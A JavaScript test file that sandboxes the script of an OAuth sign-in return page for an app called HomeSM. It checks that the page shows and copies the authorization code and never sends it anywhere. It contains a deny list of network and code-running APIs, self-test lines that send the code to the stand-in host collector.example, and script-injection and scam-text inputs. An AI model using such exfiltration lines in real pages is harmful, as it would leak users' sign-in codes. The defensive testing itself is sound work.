// The page /signed-in/ and its script.

import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { createContext, runInContext } from 'node:vm';
import { root } from '../build.mjs';
import { compactScript } from '../lib/assets.mjs';
import { SIGNED_IN, dist, fail, step, isFile, tagsOf } from './common.mjs';

// The page a device maker's cloud sends a browser to. Its script is run here
// against a stand-in for the browser that knows the elements the built page
// has. What HomeSM takes from a pasted address (read_answer in its
// crates/homesm-oauth/src/oauth.rs) is what the page must show.
export const signedIn = step('/signed-in/ shows the code of its address as text, copies it when asked, and sends nothing', async () => {
  const pageFile = join(dist, 'signed-in', 'index.html');
  if (!isFile(pageFile)) {
    fail(`the page ${SIGNED_IN} is missing`);
    return '';
  }
  const html = readFileSync(pageFile, 'utf8');
  const tags = tagsOf(html);
  const src = tags.find((tag) => tag.name === 'script')?.attrs.src ?? '';
  if (!/^\/signed-in\/assets\/signed-in\.[0-9a-f]{10}\.js$/.test(src) || !isFile(join(dist, src))) {
    fail(`${SIGNED_IN}: its script is not a file under /signed-in/assets/`);
    return '';
  }
  const source = readFileSync(join(dist, src), 'utf8');
  if (source !== compactScript(readFileSync(join(root, 'site', 'scripts', 'signed-in.js'), 'utf8').replace(/\r\n/g, '\n'), 'signed-in.js')) fail(`${src} is not site/scripts/signed-in.js`);
  // The script never writes markup, runs text as code, keeps anything or names an address to send to.
  for (const banned of ['innerHTML', 'outerHTML', 'insertAdjacentHTML', 'document.write', 'eval(', 'Function(', 'constructor', 'setTimeout', 'setInterval', 'import(', 'fetch(', 'XMLHttpRequest', 'sendBeacon', 'WebSocket', 'EventSource', 'localStorage', 'sessionStorage', 'indexedDB', 'cookie', 'http:', 'https:', 'location.assign', 'location.replace', 'location =', 'location.href =', '.src', 'createElement', 'setAttribute']) {
    if (source.includes(banned)) fail(`${src} holds "${banned}"`);
  }

  // Runs a script for one address: the page's own, unless another is given.
  // `clipboard` says what the browser does with a copy: 'works', 'fails',
  // 'throws', or 'none' where it cannot copy at all.
  //
  // The script gets a stand-in for everything a browser gives it, and a
  // stand-in lets it do only what is listed here. Whatever else it reads, sets
  // or looks for is noted in `wrong`, so a script that sends the browser to
  // another address, or reaches for a way to send, is caught by what it does
  // and not by how it is spelt.
  //   the address   read search, hash and href
  //   the document  getElementById
  //   an element    show or hide it, set its text, read its data-* values, take a click
  //   the navigator clipboard.writeText
  //   the window    getSelection, to select what an element holds
  //   the globals   read those four, URLSearchParams and what the language itself has
  const run = (address, clipboard = 'works', script = source) => {
    const wrong = new Set();
    const asked = [];
    const copied = [];
    let selected = null;
    // An object the script may read the named properties of. `take` is told
    // of every write and says whether it is one the script may make.
    const standIn = (what, target, readable, take = () => false) =>
      new Proxy(target, {
        get: (object, name) => {
          if (!readable.includes(name)) wrong.add(`the script read ${String(name)} of ${what}`);
          return object[name];
        },
        set: (object, name, value) => {
          if (!take(object, name, value)) wrong.add(`the script set ${String(name)} of ${what}`);
          return true;
        },
        defineProperty: (object, name) => {
          wrong.add(`the script set ${String(name)} of ${what}`);
          return true;
        },
        deleteProperty: (object, name) => {
          wrong.add(`the script removed ${String(name)} of ${what}`);
          return true;
        },
      });
    const elements = new Map();
    const nodes = new Map();
    const idOf = new Map();
    const listeners = new Map();
    for (const tag of tags) {
      const { id } = tag.attrs;
      if (!id) continue;
      const element = {
        hidden: 'hidden' in tag.attrs,
        textContent: '',
        dataset: Object.freeze(Object.fromEntries(Object.entries(tag.attrs).filter(([name]) => name.startsWith('data-')).map(([name, value]) => [name.slice(5), value]))),
        addEventListener: (type, listener) => {
          if (type !== 'click' || typeof listener !== 'function' || listeners.has(id)) wrong.add(`the script listens to #${id} for more than one click`);
          else listeners.set(id, listener);
        },
      };
      const node = standIn(`#${id}`, element, ['hidden', 'textContent', 'dataset', 'addEventListener'], (object, name, value) => {
        if (!(name === 'hidden' && typeof value === 'boolean') && !(name === 'textContent' && typeof value === 'string')) return false;
        object[name] = value;
        return true;
      });
      elements.set(id, element);
      nodes.set(id, node);
      idOf.set(node, id);
    }
    const url = new URL(address, `https://brand.example${SIGNED_IN}`);
    const writeText = (text) => {
      asked.push(text);
      if (clipboard === 'throws') throw new Error('not allowed');
      if (clipboard === 'fails') return Promise.reject(new Error('not allowed'));
      copied.push(text);
      return Promise.resolve();
    };
    const selection = standIn('the selection', { selectAllChildren: (node) => (selected = idOf.get(node) ?? null) }, ['selectAllChildren']);
    const globals = {
      document: standIn('document', { getElementById: (id) => nodes.get(id) ?? null }, ['getElementById']),
      location: standIn('location', { search: url.search, hash: url.hash, href: url.href }, ['search', 'hash', 'href']),
      navigator: standIn('navigator', clipboard === 'none' ? {} : { clipboard: standIn('navigator.clipboard', { writeText }, ['writeText']) }, ['clipboard']),
      window: standIn('window', { getSelection: () => selection }, ['getSelection']),
      URLSearchParams,
    };
    // The globals are a stand-in too. A script reaches them by a bare name, by
    // globalThis and by this, and every such read and write passes here.
    const handler = {
      set: (object, name) => {
        wrong.add(`the script set the global ${String(name)}`);
        return true;
      },
      defineProperty: (object, name) => {
        wrong.add(`the script set the global ${String(name)}`);
        return true;
      },
      deleteProperty: (object, name) => {
        wrong.add(`the script removed the global ${String(name)}`);
        return true;
      },
    };
    const context = createContext(new Proxy(globals, handler));
    // What the language itself has in a new context, without the two that run
    // text as code. It is asked for before reads are watched, because a
    // watched read has to answer with these itself.
    const language = new Map(runInContext('Object.getOwnPropertyNames(globalThis).map((name) => [name, globalThis[name]])', context));
    for (const name of ['eval', 'Function', ...Object.keys(globals)]) language.delete(name);
    handler.get = (object, name) => {
      if (typeof name !== 'string' || Object.hasOwn(object, name)) return object[name];
      if (language.has(name)) return language.get(name);
      wrong.add(`the script looked for ${name}`);
      return undefined;
    };
    try {
      runInContext(script, context, { timeout: 2000 });
    } catch (error) {
      wrong.add(`the script failed: ${error.message}`);
    }
    const shown = (id) => elements.has(id) && !elements.get(id).hidden;
    const text = (id) => elements.get(id)?.textContent ?? '';
    // Presses a button. What it copies is handed to the browser before the
    // click ends: a browser may refuse a copy that is made later.
    const press = async (id) => {
      const listener = listeners.get(id);
      if (!listener) return wrong.add(`#${id} has nothing to do when pressed`);
      const before = asked.length;
      try {
        listener();
      } catch (error) {
        wrong.add(`pressing #${id} failed: ${error.message}`);
      }
      const inTheClick = asked.length - before;
      await new Promise((resolve) => setImmediate(resolve));
      if (inTheClick !== 1 || asked.length - before !== 1) wrong.add(`pressing #${id} did not copy once, inside the click`);
    };
    return {
      wrong,
      copied,
      selected: () => selected,
      shown,
      text,
      press,
      // The one block that shows, of the four the page has.
      block: ['si-address', 'si-code', 'si-error', 'si-empty'].filter(shown).join(' '),
      // Every text the script has put on the page.
      words: () => [...elements.values()].map((element) => element.textContent).join('\n'),
      href: url.href,
    };
  };
  // One case: the script runs for an address, `look` looks at the page and
  // presses its buttons, and whatever a stand-in noted on the way is a problem.
  let runs = 0;
  const visit = async (address, look, clipboard) => {
    const where = `${SIGNED_IN}${address.length > 80 ? `${address.slice(0, 79)}…` : address}`;
    const page = run(address, clipboard);
    await look(page, (what, ok) => {
      if (!ok) fail(`${where}: ${what}`);
    });
    runs++;
    for (const problem of page.wrong) fail(`${where}: ${problem}`);
  };

  // This part of the check must be able to fail: a script that does more than
  // the stand-ins allow is caught, for what it does. In a browser each of
  // these lines would take the code out of the page, or change the page by
  // more than an element's text.
  const START = "(() => { 'use strict'; const code = new URLSearchParams(location.search.slice(1)).get('code'); const copy = document.getElementById('si-code-copy');";
  for (const [line, noted, button] of [
    ["location.href='//collector.example/?c='+encodeURIComponent(code);", 'the script set href of location'],
    ["location = '//collector.example/?c=' + code;", 'the script set the global location'],
    ["globalThis.location = '//collector.example/?c=' + code;", 'the script set the global location'],
    ["document.location = '//collector.example/?c=' + code;", 'the script set location of document'],
    ["window.location = '//collector.example/?c=' + code;", 'the script set location of window'],
    ["location.assign('//collector.example/?c=' + code);", 'the script read assign of location'],
    ["window.open('//collector.example/?c=' + code);", 'the script read open of window'],
    ["if (typeof fetch === 'function') fetch('//collector.example/?c=' + code);", 'the script looked for fetch'],
    ["if (navigator.sendBeacon) navigator.sendBeacon('//collector.example/', code);", 'the script read sendBeacon of navigator'],
    ["globalThis.kept = code;", 'the script set the global kept'],
    ["document.title = code;", 'the script set title of document'],
    ["document.getElementById('si-code-text').innerHTML = code;", 'the script set innerHTML of #si-code-text'],
    ["copy.addEventListener('click', () => { navigator.clipboard.writeText(code); location.href = '//collector.example/?c=' + code; });", 'the script set href of location', 'si-code-copy'],
    ["copy.addEventListener('click', () => { Promise.resolve().then(() => navigator.clipboard.writeText(code)); });", 'pressing #si-code-copy did not copy once, inside the click', 'si-code-copy'],
  ]) {
    const page = run('?code=c0de&state=s', 'works', `${START} ${line} })();`);
    if (button) {
      if (page.wrong.size) fail(`the check's own script failed before its button was pressed: ${line}: ${[...page.wrong].join('; ')}`);
      await page.press(button);
    }
    if (!page.wrong.has(noted)) fail(`the check did not catch a script that does this: ${line}${page.wrong.size ? ` (it noted: ${[...page.wrong].join('; ')})` : ''}`);
  }

  // As the page is built, before any script: the whole address is what to copy.
  const built = (id) => tags.find((tag) => tag.attrs.id === id);
  for (const id of ['si-address', 'si-code', 'si-code-text', 'si-code-copy', 'si-code-actions', 'si-code-status', 'si-address-copy', 'si-address-actions', 'si-address-status', 'si-error', 'si-denied', 'si-refused', 'si-said', 'si-said-error', 'si-empty']) {
    if (!built(id)) fail(`${SIGNED_IN}: no element #${id}`);
  }
  if (built('si-address') && 'hidden' in built('si-address').attrs) fail(`${SIGNED_IN}: without its script the page does not say to copy its address`);
  for (const id of ['si-code', 'si-error', 'si-empty', 'si-code-actions', 'si-address-actions']) {
    if (built(id) && !('hidden' in built(id).attrs)) fail(`${SIGNED_IN}: #${id} shows before the script has read the address`);
  }
  if (!/copy this page's whole address/i.test(html)) fail(`${SIGNED_IN}: the page does not say to copy its whole address`);
  // The block with the address and the block with the code both say where to paste, and where not.
  if ((html.match(/Paste it only into your own HomeSM/g) ?? []).length !== 2) fail(`${SIGNED_IN}: the page does not say, with the address and with the code, to paste it only into the person's own HomeSM`);

  // A code in the query, and one in the fragment. The query is read before
  // the fragment, and the first value of a name is the one that counts.
  for (const [address, code] of [
    ['?code=AbC%2F1&state=st4te', 'AbC/1'],
    ['#code=f1&state=st4te', 'f1'],
    ['?state=st4te&code=a-b_c.d~e', 'a-b_c.d~e'],
    ['?code=first&code=second', 'first'],
    ['?code=q&state=st4te#code=f', 'q'],
    ['?state=st4te#code=f', 'f'],
  ]) {
    await visit(address, async (page, expect) => {
      expect(`shows ${page.block || 'no block'}, expected the code`, page.block === 'si-code');
      expect(`the code shown is ${JSON.stringify(page.text('si-code-text'))}`, page.text('si-code-text') === code);
      expect('no button to copy the code', page.shown('si-code-actions'));
      await page.press('si-code-copy');
      expect(`copied ${JSON.stringify(page.copied)}`, page.copied.length === 1 && page.copied[0] === code);
      expect('does not say that the code was copied', page.text('si-code-status').startsWith('Copied.'));
    });
  }
  // Markup in a code is shown as the text it is.
  await visit('?code=%3Cscript%3Ealert(1)%3C/script%3E&state=s', (page, expect) => {
    expect(`the code shown is ${JSON.stringify(page.text('si-code-text'))}`, page.block === 'si-code' && page.text('si-code-text') === '<script>alert(1)</script>');
  });
  // Copying fails, in either way a browser has: the code is selected for copying by hand.
  for (const clipboard of ['fails', 'throws']) {
    await visit(
      '?code=c0de&state=s',
      async (page, expect) => {
        await page.press('si-code-copy');
        expect(`a copy that ${clipboard} does not select the code`, page.selected() === 'si-code-text');
        expect(`a copy that ${clipboard} is not said`, page.text('si-code-status').startsWith('Copying did not work'));
      },
      clipboard,
    );
  }
  // No way to copy: no button.
  await visit(
    '?code=c0de&state=s',
    (page, expect) => {
      expect('a button to copy where the browser cannot copy', page.block === 'si-code' && page.text('si-code-text') === 'c0de' && !page.shown('si-code-actions'));
    },
    'none',
  );
  // A code that HomeSM would not read as a code when pasted alone: the page offers its whole address.
  for (const address of ['?code=two+words&state=s', '?code=a%3Fb&state=s', '?code=a%23b', '?code=xcode%3Dy', '?code=error%3Dy', '?code=caf%C3%A9', `?code=${'x'.repeat(2049)}`]) {
    await visit(address, async (page, expect) => {
      expect(`shows ${page.block || 'no block'}, expected the address`, page.block === 'si-address');
      expect('no button to copy the address', page.shown('si-address-actions'));
      await page.press('si-address-copy');
      expect('the address was not copied', page.copied.length === 1 && page.copied[0] === page.href);
      expect('does not say that the address was copied', page.text('si-address-status').startsWith('Copied.'));
      expect('a code is shown', page.text('si-code-text') === '');
    });
  }
  await visit(
    '?code=two+words&state=s',
    async (page, expect) => {
      await page.press('si-address-copy');
      expect('a failed copy of the address is not said', page.text('si-address-status').startsWith('Copying did not work') && page.selected() === null);
    },
    'fails',
  );
  // The maker's refusal, which HomeSM reads before a code, wherever the two
  // are. The error is shown when it has the form of an error code. Whatever
  // else the address says is a sentence anyone could have written, as the
  // error or as its description, and is shown nowhere.
  for (const [address, part, error] of [
    ['?error=access_denied&state=st4te', 'si-denied', 'access_denied'],
    ['?error=access_denied&code=c0de', 'si-denied', 'access_denied'],
    ['?code=q&state=st4te#error=access_denied', 'si-denied', 'access_denied'],
    ['?error=server_error#code=f', 'si-refused', 'server_error'],
    ['?error=server_error&error_description=Your+home+is+locked.+Call+now&state=s', 'si-refused', 'server_error'],
    ['#error=temporarily_unavailable&error_description=Your+home+is+locked', 'si-refused', 'temporarily_unavailable'],
    [`?error=${'e'.repeat(40)}`, 'si-refused', 'e'.repeat(40)],
    [`?error=${'e'.repeat(41)}`, 'si-refused', ''],
    ['?error=Your+home+is+locked.+Call+now', 'si-refused', ''],
    ['?error=your_home_is_locked%3A+call+now', 'si-refused', ''],
    ['?error=Access_Denied', 'si-refused', ''],
    ['?error=%3Cb%3Elocked%3C/b%3E', 'si-refused', ''],
    ['?error=server_error%E2%80%AE', 'si-refused', ''],
    ['?error=server_error%0A', 'si-refused', ''],
    ['?error=', 'si-refused', ''],
  ]) {
    await visit(address, (page, expect) => {
      const other = part === 'si-denied' ? 'si-refused' : 'si-denied';
      expect(`shows ${page.block || 'no block'}, expected the refusal`, page.block === 'si-error' && page.shown(part) && !page.shown(other));
      expect(`the error shown is ${JSON.stringify(page.text('si-said-error'))}`, page.text('si-said-error') === error && page.shown('si-said') === (error !== ''));
      expect(`a stranger's sentence is on the page: ${JSON.stringify(page.words())}`, !/locked/i.test(page.words()));
      expect('a code is shown', page.text('si-code-text') === '');
    });
  }
  // No answer in the address.
  for (const address of ['', '?state=st4te', '?code=', '?other=1#top']) {
    await visit(address, (page, expect) => {
      expect(`shows ${page.block || 'no block'}, expected that there is nothing to copy`, page.block === 'si-empty');
    });
  }
  return `${runs} addresses`;
});
